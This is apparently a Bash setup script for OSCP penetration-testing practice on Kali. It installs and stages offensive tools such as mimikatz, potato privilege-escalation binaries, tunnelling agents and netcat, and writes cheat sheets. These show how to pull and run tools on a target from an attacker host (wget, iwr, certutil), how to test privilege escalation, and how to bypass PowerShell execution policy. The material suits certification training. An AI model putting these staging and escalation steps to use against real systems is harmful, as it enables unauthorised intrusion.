#!/usr/bin/env bash
set -euo pipefail

BASE="$HOME/Desktop/http-server"
LINUX_DIR="$BASE/linux"
WINDOWS_DIR="$BASE/windows"
DOWNLOADS_DIR="$HOME/oscp-tools-downloads"
STATE_DIR="$HOME/.cache/oscp_prep"
APT_STALE_SECONDS=$((24 * 60 * 60))
REPO_BRANCH="main"

MISSING_ITEMS=()
SKIP_SELF_UPDATE=0

for arg in "$@"; do
  case "$arg" in
    --skip-self-update) SKIP_SELF_UPDATE=1 ;;
    *) echo "[!] Unknown option: $arg" >&2; exit 2 ;;
  esac
done

log()  { echo -e "\n[+] $*"; }
warn() { echo -e "\n[!] $*"; }

self_update() {
  [[ "$SKIP_SELF_UPDATE" -eq 1 ]] && return 0

  local script_path repo_dir local_commit remote_commit
  script_path="$(readlink -f -- "${BASH_SOURCE[0]}")"
  repo_dir="$(dirname "$script_path")"

  if [[ ! -d "$repo_dir/.git" ]]; then
    warn "Self-update skipped: this copy is not running from a Git checkout."
    return 0
  fi

  log "Checking oscp_prep for updates"

  if ! git -C "$repo_dir" fetch --quiet origin "$REPO_BRANCH"; then
    warn "Could not reach GitHub; continuing with the local version."
    return 0
  fi

  local_commit="$(git -C "$repo_dir" rev-parse HEAD)"
  remote_commit="$(git -C "$repo_dir" rev-parse "origin/$REPO_BRANCH")"

  if [[ "$local_commit" == "$remote_commit" ]]; then
    echo "[+] oscp_prep is already up to date (${local_commit:0:7})."
    return 0
  fi

  if ! git -C "$repo_dir" diff --quiet || ! git -C "$repo_dir" diff --cached --quiet; then
    warn "Local changes detected in $repo_dir; skipping automatic update."
    return 0
  fi

  if git -C "$repo_dir" merge-base --is-ancestor "$local_commit" "$remote_commit"; then
    echo "[+] Updating oscp_prep ${local_commit:0:7} -> ${remote_commit:0:7}"
    if git -C "$repo_dir" pull --ff-only --quiet origin "$REPO_BRANCH"; then
      echo "[+] Update complete; restarting with the new script."
      exec "$script_path" --skip-self-update
    fi
    warn "Self-update failed; continuing with the local version."
  else
    warn "Local checkout is not a simple fast-forward from origin/$REPO_BRANCH; skipping automatic update."
  fi
}

apt_cache_is_fresh() {
  local stamp="$STATE_DIR/last-apt-update"
  [[ -f "$stamp" ]] || return 1
  local now last
  now="$(date +%s)"
  last="$(cat "$stamp" 2>/dev/null || echo 0)"
  (( now - last < APT_STALE_SECONDS ))
}

refresh_apt_if_needed() {
  mkdir -p "$STATE_DIR"
  if apt_cache_is_fresh; then
    echo "[+] APT metadata was refreshed within the last 24 hours."
    return 0
  fi

  log "Refreshing APT metadata"
  if sudo apt update; then
    date +%s > "$STATE_DIR/last-apt-update"
  else
    warn "APT update failed; attempting to continue with the existing package metadata."
  fi
}

link_as() {
  local src="$1"
  local dst_dir="$2"
  local dst_name="$3"

  if [[ -e "$src" ]]; then
    ln -sfn "$src" "$dst_dir/$dst_name"
    echo "[+] Linked: $dst_dir/$dst_name -> $src"
  else
    echo "[!] Missing: $src"
    MISSING_ITEMS+=("$src")
  fi
}

link_actual_name() {
  local src="$1"
  local dst_dir="$2"
  link_as "$src" "$dst_dir" "$(basename "$src")"
}

clean_managed_symlinks() {
  log "Refreshing managed symlinks"

  # Remove broken links first.
  find "$LINUX_DIR" "$WINDOWS_DIR" -maxdepth 1 -xtype l -delete 2>/dev/null || true

  local linux_patterns=(
    'chisel' 'ligolo-ng_agent_*' 'ligolo-agent-*' 'linpeas*' 'pspy*'
  )
  local windows_patterns=(
    'ligolo-ng_agent_*' 'ligolo-agent-*.exe' 'nc.exe' 'wget.exe' 'whoami.exe'
    'plink.exe' 'ncat.exe' 'chisel_*.exe' 'mimikatz.exe' 'Rubeus.exe'
    'SharpHound.exe' 'SharpHound.ps1' 'PowerView.ps1' 'PowerUp.ps1' 'powercat.ps1'
    'winPEAS*'
  )

  local p
  for p in "${linux_patterns[@]}"; do
    find "$LINUX_DIR" -maxdepth 1 -type l -name "$p" -delete 2>/dev/null || true
  done
  for p in "${windows_patterns[@]}"; do
    find "$WINDOWS_DIR" -maxdepth 1 -type l -name "$p" -delete 2>/dev/null || true
  done
}

link_latest_ligolo_agents() {
  local source_dir="/usr/share/ligolo-ng-common-binaries"
  [[ -d "$source_dir" ]] || { warn "Ligolo common binaries directory is missing"; return 0; }

  # Iterate version-sorted package files. Re-linking the same stable destination means
  # the newest installed version for each platform/architecture wins.
  local f base arch
  while IFS= read -r f; do
    base="$(basename "$f")"

    if [[ "$base" == *_linux_* ]]; then
      arch="${base##*_linux_}"
      link_as "$f" "$LINUX_DIR" "ligolo-agent-$arch"
    elif [[ "$base" == *_windows_*.exe ]]; then
      arch="${base##*_windows_}"
      arch="${arch%.exe}"
      link_as "$f" "$WINDOWS_DIR" "ligolo-agent-$arch.exe"
    fi
  done < <(
    find "$source_dir" -maxdepth 1 \( -type f -o -type l \) \
      \( -name 'ligolo-ng_agent_*_linux_*' -o -name 'ligolo-ng_agent_*_windows_*.exe' \) \
      -print 2>/dev/null | sort -V
  )
}

github_latest_assets() {
  local repo="$1"
  local asset_regex="$2"
  local api_url="https://api.github.com/repos/$repo/releases/latest"
  local json

  json="$(curl -fsSL -H 'Accept: application/vnd.github+json' "$api_url" || true)"
  [[ -n "$json" ]] || return 1

  printf '%s' "$json" | python3 -c '
import json, re, sys
pattern = re.compile(sys.argv[1])
try:
    data = json.load(sys.stdin)
except Exception:
    sys.exit(2)
for asset in data.get("assets", []):
    name = asset.get("name", "")
    url = asset.get("browser_download_url", "")
    if url and pattern.search(name):
        print(f"{name}|{url}")
' "$asset_regex"
}

download_latest_release_assets() {
  local repo="$1"
  local asset_regex="$2"
  local output_dir="$3"
  local cleanup_glob="$4"
  local manifest

  echo "[+] Checking latest release: $repo"
  manifest="$(github_latest_assets "$repo" "$asset_regex" || true)"

  if [[ -z "$manifest" ]]; then
    warn "No matching release assets found for $repo; keeping any existing files."
    return 0
  fi

  # Only remove the prior managed files after confirming the latest release exists.
  find "$output_dir" -maxdepth 1 -type f -name "$cleanup_glob" -delete 2>/dev/null || true

  while IFS='|' read -r asset_name asset_url; do
    [[ -n "$asset_name" && -n "$asset_url" ]] || continue
    echo "[+] Downloading: $asset_name"
    if ! curl -fsSL "$asset_url" -o "$output_dir/$asset_name"; then
      warn "Failed to download $asset_name from $repo"
      rm -f "$output_dir/$asset_name"
    fi
  done <<< "$manifest"
}

extract_latest_zip_binary() {
  local zip_glob="$1"
  local binary_name="$2"
  local output_name="$3"
  local zip_file tmpdir found

  zip_file="$(find "$DOWNLOADS_DIR" -maxdepth 1 -type f -name "$zip_glob" -print 2>/dev/null | sort -V | tail -n 1 || true)"
  [[ -n "$zip_file" ]] || { warn "No ZIP matching $zip_glob was found"; return 0; }

  tmpdir="$(mktemp -d)"
  python3 - "$zip_file" "$tmpdir" <<'PY'
import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "r") as z:
    z.extractall(sys.argv[2])
PY

  found="$(find "$tmpdir" -type f -iname "$binary_name" -print | head -n 1 || true)"
  if [[ -n "$found" ]]; then
    cp -f "$found" "$WINDOWS_DIR/$output_name"
    echo "[+] Added: $WINDOWS_DIR/$output_name"
  else
    warn "Could not find $binary_name inside $zip_file"
  fi
  rm -rf "$tmpdir"
}

self_update

mkdir -p "$LINUX_DIR" "$WINDOWS_DIR" "$DOWNLOADS_DIR" "$STATE_DIR"

sudo -v || { echo "[-] sudo access is required." >&2; exit 1; }
refresh_apt_if_needed

log "Installing/updating managed Kali packages"
APT_PACKAGES=(
  bloodyad
  bloodhound-ce-python
  bloodhound
  feroxbuster
  ghidra
  python3-impacket
  impacket-scripts
  kali-tools-windows-resources
  ligolo-ng
  ligolo-ng-common-binaries
  peass
  pspy
  rubeus
  seclists
  sharphound
  snmp-mibs-downloader
  chisel
  curl
  python3
)

if ! sudo apt install -y "${APT_PACKAGES[@]}"; then
  warn "Batch package install encountered an error; retrying packages individually."
  for pkg in "${APT_PACKAGES[@]}"; do
    if ! sudo apt install -y "$pkg"; then
      warn "Failed to install/update package: $pkg"
      MISSING_ITEMS+=("APT package: $pkg")
    fi
  done
fi

log "Refreshing SNMP MIBs"
if command -v download-mibs >/dev/null 2>&1; then
  sudo download-mibs || warn "download-mibs failed"
else
  warn "download-mibs command not found"
fi

clean_managed_symlinks

log "Linking Linux tools from Kali packages"
if command -v chisel >/dev/null 2>&1; then
  link_as "$(command -v chisel)" "$LINUX_DIR" "chisel"
fi

link_latest_ligolo_agents

for f in \
  /usr/share/peass/linpeas/linpeas.sh \
  /usr/share/peass/linpeas/linpeas_fat.sh \
  /usr/share/peass/linpeas/linpeas_small.sh \
  /usr/share/peass/linpeas/linpeas_linux_386 \
  /usr/share/peass/linpeas/linpeas_linux_amd64 \
  /usr/share/peass/linpeas/linpeas_linux_arm \
  /usr/share/peass/linpeas/linpeas_linux_arm64
do
  link_actual_name "$f" "$LINUX_DIR"
done

for f in \
  /usr/share/pspy/pspy32 \
  /usr/share/pspy/pspy32s \
  /usr/share/pspy/pspy64 \
  /usr/share/pspy/pspy64s
do
  link_actual_name "$f" "$LINUX_DIR"
done

log "Linking Windows tools from Kali packages"
for f in \
  /usr/share/windows-resources/binaries/nc.exe \
  /usr/share/windows-resources/binaries/wget.exe \
  /usr/share/windows-resources/binaries/whoami.exe \
  /usr/share/windows-resources/binaries/plink.exe \
  /usr/share/windows-resources/ncat/ncat.exe \
  /usr/share/windows-resources/binaries/chisel_386.exe \
  /usr/share/windows-resources/binaries/chisel_amd64.exe \
  /usr/share/windows-resources/binaries/chisel_arm64.exe
do
  link_actual_name "$f" "$WINDOWS_DIR"
done

link_actual_name /usr/share/windows-resources/mimikatz/x64/mimikatz.exe "$WINDOWS_DIR"
link_actual_name /usr/share/windows-resources/rubeus/Rubeus.exe "$WINDOWS_DIR"
link_actual_name /usr/share/sharphound/SharpHound.exe "$WINDOWS_DIR"
link_actual_name /usr/share/sharphound/SharpHound.ps1 "$WINDOWS_DIR"
link_actual_name /usr/share/windows-resources/powersploit/Recon/PowerView.ps1 "$WINDOWS_DIR"
link_actual_name /usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1 "$WINDOWS_DIR"
link_actual_name /usr/share/windows-resources/powercat/powercat.ps1 "$WINDOWS_DIR"

for f in \
  /usr/share/peass/winpeas/winPEAS.bat \
  /usr/share/peass/winpeas/winPEAS.ps1 \
  /usr/share/peass/winpeas/winPEASany.exe \
  /usr/share/peass/winpeas/winPEASany_ofs.exe \
  /usr/share/peass/winpeas/winPEASx64.exe \
  /usr/share/peass/winpeas/winPEASx64_ofs.exe \
  /usr/share/peass/winpeas/winPEASx86.exe \
  /usr/share/peass/winpeas/winPEASx86_ofs.exe
do
  link_actual_name "$f" "$WINDOWS_DIR"
done

log "Updating standalone tools from official GitHub releases"
download_latest_release_assets "itm4n/PrintSpoofer" 'PrintSpoofer.*\.exe$' "$WINDOWS_DIR" 'PrintSpoofer*.exe'
download_latest_release_assets "tylerdotrar/SigmaPotato" 'SigmaPotato.*\.exe$' "$WINDOWS_DIR" 'SigmaPotato*.exe'
download_latest_release_assets "BeichenDream/GodPotato" 'GodPotato.*\.exe$' "$WINDOWS_DIR" 'GodPotato*.exe'
download_latest_release_assets "ohpe/juicy-potato" 'JuicyPotato.*\.exe$' "$WINDOWS_DIR" 'JuicyPotato*.exe'
download_latest_release_assets "antonioCoco/RunasCs" 'RunasCs.*\.zip$' "$DOWNLOADS_DIR" 'RunasCs*.zip'
extract_latest_zip_binary 'RunasCs*.zip' 'RunasCs.exe' 'RunasCs.exe'

log "Creating helper scripts"
cat > "$BASE/check-broken-symlinks.sh" <<'EOF_CHECK'
#!/usr/bin/env bash
set -euo pipefail
find "$HOME/Desktop/http-server" -xtype l -printf '%p -> %l\n'
EOF_CHECK
chmod +x "$BASE/check-broken-symlinks.sh"

log "Creating TOOL-SELECTION-GUIDE.txt"
cat > "$BASE/TOOL-SELECTION-GUIDE.txt" <<'EOF_GUIDE'
OSCP TOOL SELECTION GUIDE
=========================

Folders:
  ~/Desktop/http-server/linux
  ~/Desktop/http-server/windows

GENERAL TARGET CHECKS
=====================

Linux architecture:
  uname -m
  getconf LONG_BIT

Common mappings:
  x86_64 / amd64   -> 64-bit Intel/AMD
  i386 / i686      -> 32-bit Intel
  aarch64 / arm64  -> ARM64

Windows architecture (preferred):
  PowerShell:
    [Environment]::Is64BitOperatingSystem
    [Environment]::Is64BitProcess
    $env:PROCESSOR_ARCHITECTURE

  CIM:
    Get-CimInstance Win32_OperatingSystem | Select Caption,Version,BuildNumber,OSArchitecture

  CMD fallback:
    echo %PROCESSOR_ARCHITECTURE%

  Legacy fallback when WMIC exists:
    wmic os get osarchitecture

Note: WMIC is deprecated/removed on newer Windows builds, so do not depend on it.

Windows version:
  systeminfo
  ver
  Get-CimInstance Win32_OperatingSystem | Select Caption,Version,BuildNumber,OSArchitecture

Windows privileges:
  whoami
  whoami /priv
  whoami /groups

Linux privileges:
  id
  sudo -l
  groups

POTATO TOOLS
============

Look for:
  SeImpersonatePrivilege
  SeAssignPrimaryTokenPrivilege

Practical test order:
  1. PrintSpoofer64.exe / PrintSpoofer32.exe
  2. GodPotato-NET4.exe
  3. GodPotato-NET35.exe
  4. GodPotato-NET2.exe
  5. SigmaPotato.exe
  6. SigmaPotatoCore.exe
  7. JuicyPotato.exe (older Windows targets)

PrintSpoofer test:
  PrintSpoofer64.exe -c "cmd /c whoami"

GodPotato test:
  GodPotato-NET4.exe -cmd "cmd /c whoami"

SigmaPotato test:
  SigmaPotato.exe "cmd /c whoami"

JuicyPotato:
  Primarily useful for older Windows Server-era targets.
  JuicyPotato.exe -h

WINPEAS
=======

  64-bit Windows        winPEASx64.exe
  32-bit Windows        winPEASx86.exe
  Unknown architecture  winPEASany.exe
  EXE blocked           winPEAS.bat / winPEAS.ps1

LINPEAS
=======

  Normal shell          linpeas.sh
  Minimal target        linpeas_small.sh
  More complete         linpeas_fat.sh
  x86_64 binary         linpeas_linux_amd64
  x86 binary            linpeas_linux_386
  ARM                   linpeas_linux_arm
  ARM64                 linpeas_linux_arm64

PSPY
====

  64-bit dynamic        pspy64
  64-bit static         pspy64s
  32-bit dynamic        pspy32
  32-bit static         pspy32s

LIGOLO AGENT
============

Stable names created by this script:
  Linux:
    ligolo-agent-amd64
    ligolo-agent-arm64
    ligolo-agent-386

  Windows:
    ligolo-agent-amd64.exe
    ligolo-agent-arm64.exe
    ligolo-agent-386.exe

The stable names point to the newest Ligolo agents currently installed by Kali,
so package version changes do not leave version-specific broken symlinks.

CHISEL
======

Linux:
  chisel

Windows:
  chisel_386.exe
  chisel_amd64.exe
  chisel_arm64.exe

SHARPHOUND
==========

  SharpHound.exe
  SharpHound.ps1

RUBEUS
======

  Rubeus.exe

MIMIKATZ
========

  mimikatz.exe

The hosted copy is Kali's x64 Mimikatz binary.

POWERVIEW / POWERUP / POWERCAT
==============================

  PowerView.ps1  - AD enumeration
  PowerUp.ps1    - Windows privilege escalation checks
  powercat.ps1   - PowerShell networking utility

RUNASCS
=======

  RunasCs.exe
  RunasCs.exe -h

BLOODHOUND
==========

BloodHound CE UI/server:
  bloodhound-start

Linux Python collector for BloodHound CE:
  bloodhound-ce-python

Windows collector:
  SharpHound.exe / SharpHound.ps1

QUICK DECISION TABLE
====================

Windows:
  Need Windows enum                    winPEASx64.exe / winPEASx86.exe
  Need PowerShell privesc enum         PowerUp.ps1
  Need AD enum                         PowerView.ps1 / SharpHound
  Have SeImpersonatePrivilege          PrintSpoofer / GodPotato / SigmaPotato
  Older Windows + impersonation priv   JuicyPotato
  Have valid creds                     RunasCs.exe
  Need SSH-style tunnel                plink.exe
  Need netcat                          nc.exe / ncat.exe
  Need Chisel                          chisel_amd64.exe (normally x64 Windows)

Linux:
  Need Linux enum                      linpeas.sh
  Need smaller Linux enum              linpeas_small.sh
  Need process monitoring              pspy64 / pspy64s
  Need tunnel                          ligolo-agent-amd64
  Need Chisel                          chisel
EOF_GUIDE

log "Creating HTTP-SERVER-CHEATSHEET.txt"
cat > "$BASE/HTTP-SERVER-CHEATSHEET.txt" <<'EOF_HTTP'
HTTP SERVER AND DOWNLOAD CHEATSHEET
===================================

Tool folder:
  ~/Desktop/http-server

Start HTTP server:
  cd ~/Desktop/http-server
  python3 -m http.server 8000

URLs:
  http://KALI-IP:8000/linux/FILENAME
  http://KALI-IP:8000/windows/FILENAME

LINUX DOWNLOADS
===============

wget:
  wget http://KALI-IP:8000/linux/FILENAME -O /tmp/FILENAME

curl:
  curl http://KALI-IP:8000/linux/FILENAME -o /tmp/FILENAME

Run:
  chmod +x /tmp/FILENAME
  /tmp/FILENAME

WINDOWS DOWNLOADS
=================

PowerShell:
  iwr http://KALI-IP:8000/windows/FILENAME -OutFile FILENAME
  Invoke-WebRequest http://KALI-IP:8000/windows/FILENAME -OutFile FILENAME
  (New-Object Net.WebClient).DownloadFile('http://KALI-IP:8000/windows/FILENAME', 'FILENAME')

CMD / alternatives:
  certutil -urlcache -f http://KALI-IP:8000/windows/FILENAME FILENAME
  curl.exe http://KALI-IP:8000/windows/FILENAME -o FILENAME

PowerShell scripts:
  iwr http://KALI-IP:8000/windows/FILENAME.ps1 -OutFile FILENAME.ps1
  . .\FILENAME.ps1

If PowerShell policy blocks a script:
  powershell -ep bypass
EOF_HTTP

log "Final verification"
BROKEN_COUNT="$(find "$LINUX_DIR" "$WINDOWS_DIR" -maxdepth 1 -xtype l 2>/dev/null | wc -l)"
if [[ "$BROKEN_COUNT" -eq 0 ]]; then
  echo "[+] Broken symlinks: none"
else
  warn "$BROKEN_COUNT broken symlink(s) remain:"
  find "$LINUX_DIR" "$WINDOWS_DIR" -maxdepth 1 -xtype l -printf '    %p -> %l\n' || true
fi

echo
echo "[+] Missing expected items, if any:"
if [[ "${#MISSING_ITEMS[@]}" -eq 0 ]]; then
  echo "    None"
else
  for item in "${MISSING_ITEMS[@]}"; do
    echo "    [!] $item"
  done
fi

echo
echo "[+] Tool guide: $BASE/TOOL-SELECTION-GUIDE.txt"
echo "[+] HTTP guide: $BASE/HTTP-SERVER-CHEATSHEET.txt"
echo "[+] HTTP server folder: $BASE"
echo "[+] Done."
